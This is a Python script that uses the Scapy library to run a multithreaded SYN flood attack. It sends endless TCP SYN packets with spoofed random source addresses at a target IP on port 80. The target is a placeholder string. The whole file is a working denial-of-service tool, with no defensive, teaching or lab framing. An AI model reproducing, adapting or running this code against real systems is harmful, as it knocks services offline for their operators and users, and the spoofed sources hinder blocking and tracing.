from scapy.all import IP, TCP, send, RandShort, RandIP
import threading

target_ip = "Enter target IP"
target_port = 80
num_threads = 10 

def syn_flood_thread():
    send(IP(src=RandIP(), dst=target_ip) / 
         TCP(sport=RandShort(), dport=target_port, flags="S"), 
         loop=1, 
         verbose=False)


print(f"Starting SYN Flood attack on {target_ip}:{target_port}")
print(f"Using {num_threads} threads")

threads = []
for i in range(num_threads):
    thread = threading.Thread(target=syn_flood_thread)
    thread.daemon = True
    thread.start()
    threads.append(thread)
    print(f"Thread {i+1} started")


try:
    for thread in threads:
        thread.join()
except KeyboardInterrupt:
    print("\n Attack stopped by user")